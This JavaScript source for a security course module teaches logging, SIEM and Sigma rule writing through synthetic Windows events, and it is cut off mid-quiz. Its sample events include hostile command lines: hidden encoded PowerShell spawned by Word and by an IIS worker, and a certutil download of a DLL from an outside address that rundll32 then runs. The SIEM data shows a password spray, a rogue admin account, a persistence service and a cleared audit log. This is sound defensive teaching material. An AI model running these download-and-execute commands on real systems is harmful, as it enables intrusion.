/* Module 16: Logging, SIEM and detection
   Sigma syntax follows the SigmaHQ documentation (modifiers, conditions). The in-browser evaluator supports a teaching subset.
   Windows event meanings: Microsoft Learn security auditing reference. Sysmon: Microsoft Learn (built into Windows 11 from 2026).
   Logging priorities: ASD's ACSC, CISA and partners, Best practices for event logging and threat detection (August 2024).
   All events in this module are synthetic. */
{
const {esc,h,$,$$}=CFM;
const ATT=t=>`https://attack.mitre.org/techniques/${t}/`;
const EV=n=>`https://learn.microsoft.com/previous-versions/windows/it-pro/windows-10/security/threat-protection/auditing/event-${n}`;
const SIGMA='https://sigmahq.io/docs/basics/rules.html';
const SMOD='https://sigmahq.io/docs/basics/modifiers.html';
const SCOND='https://sigmahq.io/docs/basics/conditions.html';
const SYSMON='https://learn.microsoft.com/windows/security/operating-system-security/sysmon/overview';
const BPL='https://www.cisa.gov/resources-tools/resources/best-practices-event-logging-and-threat-detection';

/* ---------- tiny YAML subset ---------- */
function yparse(src){
  const rows=src.split('\n').filter(l=>l.trim()&&!l.trim().startsWith('#')).map(l=>{if(/\t/.test(l.match(/^\s*/)[0]))throw new Error('Use spaces, not tabs, for indentation.');return{ind:l.match(/^ */)[0].length,t:l.trim()}});
  let i=0;
  const sc=v=>{v=v.trim();if(/^'.*'$/.test(v))return v.slice(1,-1).replace(/''/g,"'");if(/^".*"$/.test(v))return v.slice(1,-1);if(/^\[.*\]$/.test(v))return v.slice(1,-1).split(',').map(sc).filter(x=>x!=='');return v};
  const list=ind=>{const a=[];while(i<rows.length&&rows[i].ind===ind&&/^- /.test(rows[i].t)){a.push(sc(rows[i].t.slice(2)));i++}return a};
  const block=ind=>{if(/^- /.test(rows[i].t))return list(ind);const o={};
    while(i<rows.length&&rows[i].ind===ind){const r=rows[i],m=/^([^:]+?):(?:\s+(.*))?$/.exec(r.t);if(!m||/^- /.test(r.t))throw new Error('Line not understood: '+r.t);i++;const k=m[1].trim();
      if(m[2]!==undefined&&m[2].trim()!=='')o[k]=sc(m[2]);
      else if(i<rows.length&&rows[i].ind>ind)o[k]=block(rows[i].ind);
      else if(i<rows.length&&rows[i].ind===ind&&/^- /.test(rows[i].t))o[k]=list(ind);
      else o[k]=null}
    if(i<rows.length&&rows[i].ind>ind)throw new Error('Unexpected indentation at: '+rows[i].t);return o};
  if(!rows.length)throw new Error('The rule is empty.');
  const out=block(rows[0].ind);if(i<rows.length)throw new Error('Unexpected indentation at: '+rows[i].t);return out;
}
/* ---------- Sigma subset evaluator ---------- */
const wild=v=>new RegExp('^'+String(v).replace(/[.+^${}()|[\]\\]/g,'\\$&').replace(/\*/g,'[\\s\\S]*').replace(/\?/g,'.')+'$','i');
function fieldMatch(ev,key,val){
  const [f,...mods]=key.split('|');const known=['contains','startswith','endswith','all','re','cased'];
  mods.forEach(m=>{if(!known.includes(m))throw new Error(`Modifier "${m}" is not supported here (supported: ${known.join(', ')}).`)});
  const x=ev[f];if(x===undefined||x===null)return false;const s=String(x),cs=mods.includes('cased');
  const one=v=>{v=String(v);const a=cs?s:s.toLowerCase(),b=cs?v:v.toLowerCase();
    if(mods.includes('re'))return new RegExp(v,cs?'':'i').test(s);
    if(mods.includes('contains'))return a.includes(b);if(mods.includes('startswith'))return a.startsWith(b);if(mods.includes('endswith'))return a.endsWith(b);
    return /[*?]/.test(v)?wild(v).test(s):a===b};
  const vs=Array.isArray(val)?val:[val];return mods.includes('all')?vs.every(one):vs.some(one);
}
const selMatch=(ev,sel)=>{if(Array.isArray(sel)){if(sel.some(x=>typeof x!=='object'))throw new Error('Keyword lists are not supported here; use field: value pairs.');return sel.some(s=>selMatch(ev,s))}
  if(!sel||typeof sel!=='object')throw new Error('Each selection needs field: value pairs.');return Object.entries(sel).every(([k,v])=>fieldMatch(ev,k,v))};
function compileCond(cond,names){
  const toks=String(cond).match(/\(|\)|[A-Za-z_][\w*]*|\d+/g)||[];let p=0;
  const peek=()=>toks[p],eat=t=>{if(toks[p]!==t)throw new Error(`Condition: expected "${t}" near "${toks.slice(p).join(' ')||'end'}".`);p++};
  const pick=pat=>{const re=pat==='them'?/.*/:wild(pat);const ns=names.filter(n=>re.test(n));if(!ns.length)throw new Error(`Condition: no selection matches "${pat}".`);return ns};
  const factor=()=>{const t=peek();if(t===undefined)throw new Error('Condition ends too early.');
    if(t==='not'){p++;const f=factor();return ev=>!f(ev)}
    if(t==='('){p++;const e=expr();eat(')');return e}
    if((t==='1'||t==='all')&&toks[p+1]==='of'){p+=2;const ns=pick(toks[p++]);return t==='1'?ev=>ns.some(n=>ev.__s[n]):ev=>ns.every(n=>ev.__s[n])}
    if(!names.includes(t))throw new Error(`Condition mentions "${t}", but there is no selection with that name.`);p++;return ev=>ev.__s[t]};
  const term=()=>{let a=factor();while(peek()==='and'){p++;const b=factor(),x=a;a=ev=>x(ev)&&b(ev)}return a};
  const expr=()=>{let a=term();while(peek()==='or'){p++;const b=term(),x=a;a=ev=>x(ev)||b(ev)}return a};
  const f=expr();if(p<toks.length)throw new Error(`Condition: unexpected "${toks[p]}".`);return f;
}
function runSigma(src,events){
  const r=yparse(src);if(!r.detection||typeof r.detection!=='object')throw new Error('The rule needs a detection: block.');
  const det=r.detection,cond=det.condition;if(!cond)throw new Error('detection: needs a condition.');
  const names=Object.keys(det).filter(k=>k!=='condition');const f=compileCond(cond,names);
  return{title:r.title||'(untitled)',level:r.level||'',hits:events.map(ev=>{const s={};names.forEach(n=>s[n]=selMatch(ev,det[n]));return f({...ev,__s:s})})};
}
CFM.sigma={yparse,runSigma};

/* ---------- process events (Sysmon event ID 1 style) ---------- */
const PE=[
{UtcTime:'2026-12-09 08:02:11',Computer:'WS-114',User:'CORP\\j.lee',ParentImage:'C:\\Windows\\explorer.exe',Image:'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',CommandLine:'"chrome.exe"',bad:0},
{UtcTime:'2026-12-09 08:15:40',Computer:'WEB-01',User:'IIS APPPOOL\\shop',ParentImage:'C:\\Windows\\System32\\inetsrv\\w3wp.exe',Image:'C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\csc.exe',CommandLine:'csc.exe /noconfig /fullpaths @"C:\\Windows\\Microsoft.NET\\Framework64\\v4.0.30319\\Temporary ASP.NET Files\\shop\\a1b2.cmdline"',bad:0},
{UtcTime:'2026-12-09 09:01:03',Computer:'WS-201',User:'CORP\\it.admin',ParentImage:'C:\\Windows\\explorer.exe',Image:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',CommandLine:'powershell.exe',bad:0},
{UtcTime:'2026-12-09 09:30:00',Computer:'FS-01',User:'CORP\\svc_backup',ParentImage:'C:\\Windows\\System32\\svchost.exe',Image:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',CommandLine:'powershell.exe -NoProfile -ExecutionPolicy Bypass -File D:\\scripts\\nightly-backup.ps1',bad:0},
{UtcTime:'2026-12-09 10:12:55',Computer:'WS-114',User:'CORP\\j.lee',ParentImage:'C:\\Windows\\explorer.exe',Image:'C:\\Windows\\System32\\cmd.exe',CommandLine:'"C:\\Windows\\System32\\cmd.exe"',bad:0},
{UtcTime:'2026-12-09 11:47:20',Computer:'WEB-01',User:'IIS APPPOOL\\shop',ParentImage:'C:\\Windows\\System32\\inetsrv\\w3wp.exe',Image:'C:\\Windows\\System32\\cmd.exe',CommandLine:'cmd.exe /c whoami',bad:1},
{UtcTime:'2026-12-09 11:48:02',Computer:'WEB-01',User:'IIS APPPOOL\\shop',ParentImage:'C:\\Windows\\System32\\inetsrv\\w3wp.exe',Image:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',CommandLine:'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA',bad:1},
{UtcTime:'2026-12-09 12:05:31',Computer:'WS-207',User:'CORP\\a.khan',ParentImage:'C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE',Image:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',CommandLine:'powershell.exe -nop -w hidden -EncodedCommand JABjAD0ATgBlAHcALQBPAGIA',bad:1},
{UtcTime:'2026-12-09 12:05:44',Computer:'WS-207',User:'CORP\\a.khan',ParentImage:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',Image:'C:\\Windows\\System32\\certutil.exe',CommandLine:'certutil.exe -urlcache -split -f http://203.0.113.50/update.txt C:\\Users\\Public\\u.dll',bad:1},
{UtcTime:'2026-12-09 12:06:10',Computer:'WS-207',User:'CORP\\a.khan',ParentImage:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',Image:'C:\\Windows\\System32\\rundll32.exe',CommandLine:'rundll32.exe C:\\Users\\Public\\u.dll,Start',bad:1},
{UtcTime:'2026-12-09 13:20:00',Computer:'WS-301',User:'CORP\\m.ito',ParentImage:'C:\\Program Files\\Microsoft Office\\root\\Office16\\EXCEL.EXE',Image:'C:\\Windows\\splwow64.exe',CommandLine:'splwow64.exe 12288',bad:0},
{UtcTime:'2026-12-09 14:02:18',Computer:'WS-201',User:'CORP\\it.admin',ParentImage:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',Image:'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe',CommandLine:'powershell.exe -EncodedCommand RwBlAHQALQBTAGUAcgB2AGkAYwBlAA==',bad:0},
{UtcTime:'2026-12-09 15:10:41',Computer:'DB-01',User:'NT SERVICE\\MSSQLSERVER',ParentImage:'C:\\Program Files\\Microsoft SQL Server\\MSSQL16.MSSQLSERVER\\MSSQL\\Binn\\sqlservr.exe',Image:'C:\\Windows\\System32\\cmd.exe',CommandLine:'cmd.exe /c "dir C:\\Users"',bad:1},
{UtcTime:'2026-12-09 16:44:09',Computer:'WS-114',User:'CORP\\j.lee',ParentImage:'C:\\Windows\\System32\\svchost.exe',Image:'C:\\Windows\\System32\\msiexec.exe',CommandLine:'msiexec.exe /V',bad:0}];
const RULESETS={
web:`title: Web or database server spawns a shell
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith:
      - '\\w3wp.exe'
      - '\\sqlservr.exe'
      - '\\httpd.exe'
    Image|endswith:
      - '\\cmd.exe'
      - '\\powershell.exe'
  condition: selection
level: high`,
office:`title: Office application starts a script host
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    ParentImage|endswith:
      - '\\WINWORD.EXE'
      - '\\EXCEL.EXE'
      - '\\POWERPNT.EXE'
    Image|endswith:
      - '\\powershell.exe'
      - '\\cmd.exe'
      - '\\wscript.exe'
  condition: selection
level: high`,
enc:`title: Encoded PowerShell command
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\powershell.exe'
    CommandLine|contains:
      - ' -enc '
      - ' -EncodedCommand '
  condition: selection
level: medium`,
broad:`title: Any shell (too broad)
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith:
      - '\\powershell.exe'
      - '\\cmd.exe'
  condition: selection
level: low`,
tuned:`title: Any shell, minus known admin activity
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith:
      - '\\powershell.exe'
      - '\\cmd.exe'
  filter_admin:
    User:
      - 'CORP\\it.admin'
      - 'CORP\\svc_backup'
  filter_interactive:
    ParentImage|endswith: '\\explorer.exe'
  condition: selection and not 1 of filter_*
level: medium`,
lolbin:`title: Download with certutil
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    Image|endswith: '\\certutil.exe'
    CommandLine|contains|all:
      - 'urlcache'
      - 'http'
  condition: selection
level: high`};
const RLAB={web:'Server spawns shell',office:'Office spawns script',enc:'Encoded PowerShell',broad:'Too broad',tuned:'Tuned with a filter',lolbin:'certutil download'};
const short=p=>String(p).split('\\').pop();
function sigmaLab(box){
  box.className='panel';
  box.innerHTML=`<h3>Write a Sigma rule, test it on real-looking events</h3><p class="mini" style="margin:0 0 8px">Sigma is a vendor-neutral YAML format for detection rules. Pick a starting rule or edit it, then see which of the ${PE.length} process events it catches. Red rows are known-malicious.</p>
<div style="display:flex;gap:6px;flex-wrap:wrap;margin-bottom:6px">${Object.keys(RULESETS).map(k=>`<button type="button" class="toggle sp" data-k="${k}" style="min-width:0;padding:4px 10px;font-family:Inter,sans-serif;font-size:14px">${RLAB[k]}</button>`).join('')}</div>
<textarea class="mono sy" rows="14" spellcheck="false" aria-label="Sigma rule" style="width:100%;box-sizing:border-box;font-size:13px"></textarea>
<p class="fb ss" style="margin:6px 0"></p><div class="tablebox"><table class="stack"><thead><tr><th>Time</th><th>Host</th><th>Parent → process</th><th>Command line</th><th>Result</th></tr></thead><tbody class="sr"></tbody></table></div>`;
  const ta=$('.sy',box);
  const draw=()=>{let res;try{res=runSigma(ta.value,PE)}catch(e){$('.ss',box).className='fb ss no';$('.ss',box).textContent=e.message;$('.sr',box).innerHTML='';return null}
    let tp=0,fp=0,fn=0;PE.forEach((e,i)=>{const m=res.hits[i];if(m&&e.bad)tp++;else if(m)fp++;else if(e.bad)fn++});
    const tot=PE.filter(e=>e.bad).length;
    $('.ss',box).className='fb ss '+(fp===0&&tp>0?'ok':fp>tp?'no':'');
    $('.ss',box).innerHTML=`<b>${esc(res.title)}</b>: ${tp+fp} alerts. True positives ${tp}, false positives ${fp}; it misses ${fn} of the ${tot} malicious events.${tp+fp?` Precision ${Math.round(tp/(tp+fp)*100)}%.`:''}`;
    $('.sr',box).innerHTML=PE.map((e,i)=>{const m=res.hits[i],lab=m?(e.bad?'TP':'FP'):(e.bad?'missed':'');
      return`<tr style="${e.bad?'box-shadow:inset 3px 0 0 var(--red)':''}"><td class="mono" style="font-size:12px">${esc(e.UtcTime.slice(11))}</td><td class="mono" style="font-size:12px">${esc(e.Computer)}</td><td class="mono" style="font-size:12px;overflow-wrap:anywhere">${esc(short(e.ParentImage))} → ${esc(short(e.Image))}</td><td class="mono" style="font-size:12px;overflow-wrap:anywhere">${esc(e.CommandLine)}</td><td><b style="color:${lab==='TP'?'var(--tcp)':lab?'var(--red)':'var(--muted)'}">${lab||'·'}</b></td></tr>`}).join('');
    return{tp,fp,fn}};
  ta.addEventListener('input',()=>{$$('.sp',box).forEach(x=>x.classList.remove('on'));draw()});
  box.addEventListener('click',e=>{const b=e.target.closest('.sp');if(!b)return;$$('.sp',box).forEach(x=>x.classList.toggle('on',x===b));ta.value=RULESETS[b.dataset.k];draw()});
  ta.value=RULESETS.web;$('.sp',box).classList.add('on');draw();box._run=v=>{ta.value=v;return draw()};
}
const sigmaTest=box=>{const f=[],R=k=>box._run(RULESETS[k]),eq=(a,b)=>a&&a.tp===b[0]&&a.fp===b[1]&&a.fn===b[2];
  const exp={web:[3,0,3],office:[1,0,5],enc:[2,1,4],broad:[4,4,2],tuned:[4,0,2],lolbin:[1,0,5]};
  Object.entries(exp).forEach(([k,v])=>{const r=R(k);if(!eq(r,v))f.push(`sigma: ${k} expected TP/FP/FN ${v}, got ${r?[r.tp,r.fp,r.fn]:'error'}`)});
  if(box._run('title: x\ndetection:\n  sel:\n    Image|endswith: x\n  condition: nothing')!==null)f.push('sigma: unknown selection in condition should error');
  if(box._run('title: x\ndetection:\n  sel:\n    Image|base64: x\n  condition: sel')!==null)f.push('sigma: unsupported modifier should error');
  const any=box._run(`title: any of\ndetection:\n  selection_a:\n    Image|endswith: '\\certutil.exe'\n  selection_b:\n    Image|endswith: '\\rundll32.exe'\n  condition: 1 of selection_*`);if(!eq(any,[2,0,4]))f.push('sigma: 1 of selection_* failed');
  R('web');return f};

/* ---------- SIEM lab: security events ---------- */
const SPRAY='198.51.100.23';
const USERS=['a.khan','b.osei','c.novak','d.pereira','e.smith','f.wong','g.rossi','h.tanaka','i.ivanova','j.lee','k.muller','l.dubois','m.garcia','n.ali','o.berg','p.costa','q.zhou','r.singh','s.cohen','t.nguyen','u.kowalski','v.hall','w.jones','x.lopez','y.kim'];
const SEC=(()=>{const L=[],add=o=>L.push(o);
  [['07:58:12','a.khan','10.0.4.27','WS-207'],['08:01:40','j.lee','10.0.4.14','WS-114'],['08:03:05','m.ito','10.0.4.31','WS-301'],['08:30:52','it.admin','10.0.4.21','WS-201']].forEach(([t,u,ip,h])=>add({time:'2026-12-09 '+t,host:'DC-01',event:4624,user:u,src_ip:ip,logon_type:3,workstation:h}));
  [['09:40:11','b.osei','10.0.4.40','WS-140'],['10:02:33','c.novak','10.0.4.52','WS-152'],['10:15:09','d.pereira','10.0.4.61','WS-161'],['11:20:47','e.smith','10.0.4.73','WS-173'],['12:01:15','f.wong','10.0.4.85','WS-185'],['13:44:02','g.rossi','10.0.4.90','WS-190'],['14:10:28','m.garcia','10.0.4.66','WS-166'],['15:32:54','h.tanaka','10.0.4.97','WS-197'],['16:05:10','i.ivanova','10.0.4.102','WS-202']].forEach(([t,u,ip,h])=>add({time:'2026-12-09 '+t,host:'DC-01',event:4624,user:u,src_ip:ip,logon_type:3,workstation:h}));
  add({time:'2026-12-09 17:30:00',host:'FS-01',event:4624,user:'svc_backup',src_ip:'10.0.2.5',logon_type:5,workstation:'FS-01'});
  add({time:'2026-12-09 19:02:44',host:'VPN-GW',event:4624,user:'j.lee',src_ip:'203.0.113.77',logon_type:3,workstation:'unknown'});
  add({time:'2026-12-09 19:05:13',host:'VPN-GW',event:4625,user:'j.lee',src_ip:'203.0.113.77',logon_type:3,status:'bad password'});
  add({time:'2026-12-09 09:12:40',host:'DC-01',event:4625,user:'j.lee',src_ip:'10.0.4.14',logon_type:3,status:'bad password'});
  USERS.forEach((u,i)=>{const s=10+i*13,ss=String(s%60).padStart(2,'0');
    add({time:`2026-12-10 03:${String(8+Math.floor(s/60)).padStart(2,'0')}:${ss}`,host:'VPN-GW',event:4625,user:u,src_ip:SPRAY,logon_type:3,status:'bad password'})});
  add({time:'2026-12-10 03:14:07',host:'VPN-GW',event:4624,user:'m.garcia',src_ip:SPRAY,logon_type:3,workstation:'unknown'});
  add({time:'2026-12-10 03:16:30',host:'FS-01',event:4624,user:'m.garcia',src_ip:'10.8.0.66',logon_type:10,workstation:'VPN-10.8.0.66'});
  add({time:'2026-12-10 03:21:12',host:'DC-01',event:4720,actor:'m.garcia',user:'helpdesk2',detail:'A user account was created'});
  add({time:'2026-12-10 03:22:48',host:'FS-01',event:4732,actor:'m.garcia',member:'helpdesk2',group:'Administrators',detail:'A member was added to a security-enabled local group'});
  add({time:'2026-12-10 03:29:55',host:'FS-01',event:4624,user:'helpdesk2',src_ip:'10.8.0.66',logon_type:10,workstation:'VPN-10.8.0.66'});
  add({time:'2026-12-10 03:30:41',host:'FS-01',event:7045,actor:'helpdesk2',service:'WinUpdateHelper',image:'C:\\ProgramData\\wuh\\wuhelper.exe',start_type:'auto start',detail:'A service was installed in the system'});
  add({time:'2026-12-10 03:41:19',host:'FS-01',event:1102,actor:'helpdesk2',detail:'The audit log was cleared'});
  add({time:'2026-12-10 07:55:02',host:'DC-01',event:4624,user:'j.lee',src_ip:'10.0.4.14',logon_type:3,workstation:'WS-114'});
  return L})();
const FIELDS=['time','host','event','user','src_ip','logon_type','status','workstation','actor','member','group','service','image','start_type','detail'];
function siem(q){
  q=q.trim();if(q==='fields')return{o:'Fields: '+FIELDS.join(', ')+'\nEvent IDs in this data: 4624 logon, 4625 failed logon, 4720 account created, 4732 added to local group, 7045 service installed, 1102 audit log cleared'};
  const m=/^search\b(.*)$/.exec(q);if(!m)return null;
  const parts=m[1].split('|').map(s=>s.trim());let rows=SEC.slice();
  const terms=parts[0]?parts[0].match(/\w+=("[^"]*"|\S+)/g)||[]:[];
  if(parts[0]&&parts[0].replace(/\w+=("[^"]*"|\S+)/g,'').trim())return{e:'search: use field=value terms, for example search event=4625 src_ip=198.51.100.23'};
  for(const t of terms){const [f,...r]=t.split('=');let v=r.join('=').replace(/^"|"$/g,'');if(!FIELDS.includes(f))return{e:`search: unknown field "${f}". Type fields to list them.`};const re=wild(v);rows=rows.filter(x=>x[f]!==undefined&&re.test(String(x[f])))}
  let cols=null,txt=null;
  for(const st of parts.slice(1)){let mm;
    if((mm=/^stats\s+(count|dc\((\w+)\))(?:\s+by\s+(\w+))?$/.exec(st))){const agg=mm[1],df=mm[2],by=mm[3];if(df&&!FIELDS.includes(df)||by&&!FIELDS.includes(by))return{e:'stats: unknown field.'};
      const g=new Map();rows.forEach(x=>{const k=by?String(x[by]??''):'';if(!g.has(k))g.set(k,[]);g.get(k).push(x)});
      const name=df?`dc(${df})`:'count';rows=[...g].map(([k,xs])=>({...(by?{[by]:k}:{}),[name]:df?new Set(xs.map(x=>x[df]).filter(v=>v!==undefined)).size:xs.length}));cols=[...(by?[by]:[]),name]}
    else if((mm=/^table\s+([\w,\s]+)$/.exec(st))){cols=mm[1].split(/[\s,]+/).filter(Boolean);const bad=cols.find(c=>!FIELDS.includes(c)&&!/^(count|dc\(\w+\))$/.test(c));if(bad)return{e:`table: unknown field "${bad}".`}}
    else if((mm=/^sort\s+(-?)([\w()]+)$/.exec(st))){const d=mm[1]?-1:1,f=mm[2];rows=rows.slice().sort((a,b)=>{const x=a[f],y=b[f];return(typeof x==='number'&&typeof y==='number'?x-y:String(x??'').localeCompare(String(y??'')))*d})}
    else if((mm=/^head\s+(\d+)$/.exec(st)))rows=rows.slice(0,+mm[1]);
    else return{e:`Unknown command "${st.split(' ')[0]}". Use stats, table, sort or head after a |.`}}
  if(!rows.length)return{o:'No results.'};
  cols=cols||['time','host','event','user','src_ip','actor','detail'].filter(c=>rows.some(r=>r[c]!==undefined));
  const w=cols.map(c=>Math.max(c.length,...rows.map(r=>String(r[c]??'').length)));
  txt=[cols.map((c,i)=>c.padEnd(w[i])).join('  '),...rows.map(r=>cols.map((c,i)=>String(r[c]??'').padEnd(w[i])).join('  '))].join('\n').replace(/ +$/gm,'');
  return{o:txt+`\n\n${rows.length} result${rows.length>1?'s':''}`};
}
const LCMD={help:{o:`Overnight, the VPN gateway and FS-01 behaved oddly. Investigate the last two
days of security events. Query language (a small Splunk-like subset):

  search field=value [field=value ...] | stats count by FIELD
                                       | stats dc(FIELD) by FIELD
                                       | table F1,F2,...
                                       | sort [-]FIELD | head N
  Values accept * wildcards. Type fields to see all field names.

Start with: search event=4625 | stats count by src_ip`}};

CFM.register({id:16,title:'Logging, SIEM and detection',
intro:`<p class="lead">Prevention fails eventually. Detection is how you find out in minutes instead of months: collect the right logs, put them in one searchable place, and write rules that catch attacker behaviour without drowning analysts in noise.</p><p>You will write Sigma rules and measure their true and false positives, then hunt through a night of Windows security events to reconstruct an intrusion.</p>`,
hero:{t:'custom',render:sigmaLab,test:sigmaTest},
sections:[
{id:'pipeline',title:'From event to alert',nav:'Pipeline',cols:true,blocks:[
{t:'steps',title:'The detection pipeline',steps:[
{m:'Generate',d:'Systems write events: Windows Event Logs, Sysmon, Linux auth.log and auditd, firewalls, proxies, DNS, cloud audit logs such as AWS CloudTrail, and application logs.'},
{m:'Collect',d:'Agents or forwarders ship events off the host quickly, so an attacker who clears local logs (event 1102) cannot erase the copy.'},
{m:'Normalise',d:'Different sources name the same thing differently (src_ip, SourceAddress, client.ip). A common schema such as Elastic Common Schema or OCSF lets one rule work across sources.'},
{m:'Store and search',tag:'SIEM',d:'A Security Information and Event Management system indexes events for search and keeps them for investigations and compliance.'},
{m:'Detect',tag:'rules',d:'Rules, often written in Sigma and converted to each SIEM\'s query language, run continuously and raise alerts.'},
{m:'Triage and respond',d:'An analyst decides whether an alert is real, and escalates to incident response (module 17). Feedback tunes the rules.'}],
src:`Logging priorities from <a href="${BPL}">Best practices for event logging and threat detection</a> (ASD's ACSC, CISA and partners, 2024).`},
{t:'html',h:`<h3>What to collect first</h3><p>The joint guidance stresses an enterprise-approved logging policy, centralised collection, secure storage with integrity protection, and a focus on events that reveal living-off-the-land techniques, where attackers use built-in tools instead of malware.</p>
<div class="tablebox"><table class="stack"><thead><tr><th>Source</th><th>Key events</th></tr></thead><tbody>
<tr><td><b>Windows Security log</b></td><td><a href="${EV(4624)}">4624</a> logon (with logon type), <a href="${EV(4625)}">4625</a> failed logon, <a href="${EV(4720)}">4720</a> account created, <a href="${EV(4732)}">4732</a> added to a local group, <a href="${EV(1102)}">1102</a> audit log cleared, <a href="${EV(4688)}">4688</a> process created</td></tr>
<tr><td><b>Sysmon</b></td><td>Process creation with full command line and parent (event 1), network connections (3), file creation (11). Built into Windows 11 and Windows Server 2025 as an optional feature since 2026 (<a href="${SYSMON}">Microsoft Learn</a>).</td></tr>
<tr><td><b>PowerShell</b></td><td>Script block logging (event 4104) records the code PowerShell actually ran, even if it arrived encoded.</td></tr>
<tr><td><b>Linux</b></td><td>auth.log or the journal for SSH and sudo; auditd for watched files and commands.</td></tr>
<tr><td><b>Network and cloud</b></td><td>Firewall, VPN, DNS and proxy logs; cloud control-plane logs such as CloudTrail and Microsoft Entra sign-in logs.</td></tr></tbody></table></div>
<h3>Logon types worth knowing</h3><p>In 4624 and 4625: <b>2</b> interactive (at the keyboard), <b>3</b> network (file shares, most remote auth), <b>5</b> service, <b>10</b> RemoteInteractive (Remote Desktop), <b>11</b> cached credentials (<a href="${EV(4624)}">Microsoft Learn</a>).</p>`}]},
{id:'sigma',title:'Detection engineering with Sigma',nav:'Sigma',cols:true,blocks:[
{t:'html',h:`<p>A Sigma rule has metadata (title, level, ATT&amp;CK tags), a <b>logsource</b> that says which events it applies to, and a <b>detection</b> block: named selections plus a condition (<a href="${SIGMA}">Sigma rules</a>).</p><ul><li>Inside one selection, different fields are joined with AND.</li><li>A list of values for one field is OR, unless you add the <code>|all</code> modifier (<a href="${SMOD}">modifiers</a>).</li><li><code>|contains</code>, <code>|startswith</code>, <code>|endswith</code> and <code>|re</code> change how values match; matching ignores case by default.</li><li>The condition combines selections with <code>and</code>, <code>or</code>, <code>not</code>, brackets, and <code>1 of selection_*</code> (<a href="${SCOND}">conditions</a>).</li></ul><p>The rule above runs in your browser on a teaching subset of the format. Real rules are converted to SIEM queries with sigma-cli.</p>`},
{t:'html',h:`<h3>Good rules are about behaviour</h3><p>David Bianco's Pyramid of Pain ranks indicators by how much it costs an attacker when you detect them: hash values and IP addresses are trivial to change, tools and tactics, techniques and procedures (TTPs) are hard. A rule for "Office starts PowerShell" survives a new malware sample; a hash does not.</p>
<h3>Measure, then tune</h3><p>Every rule trades misses against false positives. In the tester, "Too broad" catches 4 of the 6 attacks but also 4 legitimate events. "Tuned with a filter" removes all 4 false positives, at the cost of never alerting on shells started by the filtered accounts or from Explorer, which an attacker at the keyboard could exploit. That is why filters should be as narrow as possible, and documented.</p><h3>Keep ATT&amp;CK tags current</h3><p>Rules carry ATT&amp;CK tags so coverage can be measured. ATT&amp;CK v19 (April 2026) split the old Defense Evasion tactic into <b>Stealth</b> (TA0005) and <b>Defense Impairment</b> (TA0112), and moved some techniques: clearing Windows event logs, once T1070.001, is now <a href="${ATT('T1685/005')}">T1685.005</a>. Rules tagged with old IDs need remapping (<a href="https://attack.mitre.org/resources/updates/updates-april-2026/">ATT&amp;CK April 2026 update</a>).</p>`}]},
{id:'lab',title:'Lab: reconstruct the night',nav:'Lab',blocks:[
{t:'terminal',prompt:'analyst@siem>',start:'help',cmds:LCMD,fallback:c=>siem(c),intro:'<p>Fifty synthetic Windows security events from a domain controller, a VPN gateway and a file server. Use the query language to answer the questions below.</p>',
chips:['help','fields','search event=4625 | stats count by src_ip','search event=4625 src_ip=198.51.100.23 | stats dc(user) by src_ip','search event=4624 src_ip=198.51.100.23 | table time,host,user,logon_type','search user=m.garcia | table time,host,event,src_ip,logon_type','search actor=* | table time,host,event,actor,user,member,group,service','search event=7045 | table time,host,service,image,start_type','search event=1102'],
testCmds:['search event=4624 | stats count by host','search host=FS-01 | sort time | head 3','search event=4625 | stats count by user | sort -count | head 5'],expectErr:[]},
{t:'custom',render:()=>{},test:()=>{const f=[],r=q=>(siem(q)||{}).o||'';
  if(!/198\.51\.100\.23\s+25/.test(r('search event=4625 | stats count by src_ip')))f.push('siem: spray IP should have 25 failures');
  if(!/\s25\b/.test(r('search event=4625 src_ip=198.51.100.23 | stats dc(user) by src_ip')))f.push('siem: dc(user) should be 25');
  if(!/03:14:07.*m\.garcia/.test(r('search event=4624 src_ip=198.51.100.23 | table time,host,user,logon_type')))f.push('siem: success missing');
  if(!/wuhelper\.exe/.test(r('search event=7045 | table time,host,service,image,start_type')))f.push('siem: service missing');
  if(!/helpdesk2/.test(r('search event=1102')))f.push('siem: log clear actor missing');
  if(!(siem('search nosuch=1')||{}).e)f.push('siem: unknown field should error');
  if(siem('select * from logs')!==null)f.push('siem: non-search should fall through');
  if(SEC.length!==50)f.push('siem: expected 50 events, got '+SEC.length);
  return f}},
{t:'check',title:'Your investigation',intro:'Every answer comes from a query.',qs:[
{q:'Which IP address produced the burst of failed logons?',ph:'IP address',ans:[SPRAY],ok:'Correct. A documentation-range address standing in for an external attacker.',hint:'search event=4625 | stats count by src_ip'},
{q:'How many different accounts did it try?',ph:'number',ans:['25'],ok:'Correct. One attempt each against many accounts is password spraying (ATT&CK T1110.003): it stays under per-account lockout thresholds.',hint:'stats dc(user) by src_ip'},
{q:'Which account did the attacker get into?',ph:'user name',mode:'ci',ans:['m.garcia'],ok:'Correct. A spray only needs one weak password.',hint:'search event=4624 src_ip=198.51.100.23 | table time,host,user,logon_type'},
{q:'At what time did that first successful logon happen? (HH:MM:SS)',ph:'HH:MM:SS',ans:['03:14:07','2026-12-10 03:14:07'],ok:'Correct. Your incident timeline starts here (module 17).',hint:'Same query, time column.'},
